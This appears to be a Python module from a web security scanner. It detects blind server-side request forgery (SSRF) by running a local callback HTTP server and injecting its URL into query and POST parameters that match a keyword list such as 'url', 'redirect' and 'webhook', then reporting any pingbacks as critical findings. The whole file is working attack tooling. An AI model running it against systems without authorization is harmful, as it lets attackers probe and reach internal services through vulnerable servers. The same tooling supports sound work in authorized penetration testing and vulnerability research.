"""
Module: ssrf_oob - Blind SSRF with built-in OOB HTTP/DNS callback server
Starts a local listener, injects it as the SSRF payload, catches pingbacks
"""
import threading
import socket
import time
import uuid
import http.server
import urllib.parse
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

HITS = []
SERVER_PORT = 8877
SERVER_HOST = "0.0.0.0"

URL_PARAMS = [
    "url", "uri", "src", "source", "dest", "destination",
    "redirect", "return", "next", "target", "link", "href",
    "path", "resource", "file", "endpoint", "callback",
    "webhook", "proxy", "fetch", "load", "image", "img",
    "request", "host", "domain", "api", "service", "open",
]


class _OOBHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        HITS.append({
            "path": self.path,
            "client": self.client_address[0],
            "time": time.time(),
        })
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, format, *args):
        pass  # suppress default logging


def _get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def _start_server():
    server = http.server.HTTPServer((SERVER_HOST, SERVER_PORT), _OOBHandler)
    t = threading.Thread(target=server.serve_forever)
    t.daemon = True
    t.start()
    return server


def _inject_param(url, param, payload):
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    params[param] = [payload]
    new_query = urlencode(params, doseq=True)
    return urlunparse(parsed._replace(query=new_query))


def run(urls, config, requester, logger):
    findings = []
    HITS.clear()

    local_ip = _get_local_ip()
    callback_base = f"http://{local_ip}:{SERVER_PORT}"

    logger.info(f"  [ssrf_oob] OOB server listening on {callback_base}")

    try:
        server = _start_server()
    except OSError:
        findings.append({
            "module": "ssrf_oob",
            "severity": "Info",
            "url": config["url"],
            "title": "OOB Server Failed to Start",
            "description": f"Port {SERVER_PORT} may already be in use. Try: kill $(lsof -t -i:{SERVER_PORT})",
            "evidence": f"Port: {SERVER_PORT}",
        })
        return findings

    tested = set()

    for url in urls:
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        url_params = [p for p in params if any(kw in p.lower() for kw in URL_PARAMS)]

        for param in url_params:
            token = uuid.uuid4().hex[:8]
            payload = f"{callback_base}/ssrf-{token}-{param}"
            key = f"{url}:{param}"
            if key in tested:
                continue
            tested.add(key)

            test_url = _inject_param(url, param, payload)
            requester.get(test_url)

            # Also try POST
            requester.post(url, data={param: payload})

    # Wait up to 5 seconds for callbacks
    logger.info("  [ssrf_oob] Waiting 5s for OOB callbacks...")
    time.sleep(5)
    server.shutdown()

    if HITS:
        for hit in HITS:
            # Extract which URL/param triggered it from the path token
            path = hit["path"]
            findings.append({
                "module": "ssrf_oob",
                "severity": "Critical",
                "url": config["url"],
                "title": "Blind SSRF Confirmed (OOB Callback Received)",
                "description": (
                    "Target server made an outbound HTTP request to our OOB listener. "
                    "Blind SSRF confirmed. The server can reach external hosts."
                ),
                "evidence": (
                    f"Callback path: {path} | "
                    f"From IP: {hit['client']} | "
                    f"Time: {time.strftime('%H:%M:%S', time.localtime(hit['time']))}"
                ),
            })
    else:
        findings.append({
            "module": "ssrf_oob",
            "severity": "Info",
            "url": config["url"],
            "title": "No OOB Callbacks Received",
            "description": (
                "No blind SSRF detected via OOB. Target may be firewalled from outbound "
                "requests, or no SSRF-vulnerable parameters were found."
            ),
            "evidence": f"Listener: {callback_base} | Tested params: {len(tested)}",
        })

    return findings
